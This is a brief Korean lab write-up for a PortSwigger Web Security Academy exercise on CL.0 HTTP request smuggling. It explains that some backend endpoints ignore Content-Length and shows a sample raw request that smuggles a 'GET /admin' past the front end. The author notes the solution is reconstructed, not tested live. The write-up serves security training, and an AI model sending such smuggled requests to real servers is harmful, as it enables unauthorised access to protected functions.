# CL.0 요청 스머글링

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/browser/cl-0/lab-cl-0-request-smuggling)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

CL.0 스머글링.

## 풀이

백엔드가 특정 엔드포인트에서 Content-Length를 무시(0처럼 처리)하는 점을 악용.

```
POST /resources/.../file HTTP/1.1
Content-Length: 30

GET /admin HTTP/1.1
Foo: x
```

## 포인트

- CL을 무시하는 엔드포인트(정적 파일 등)를 찾는 것이 핵심.
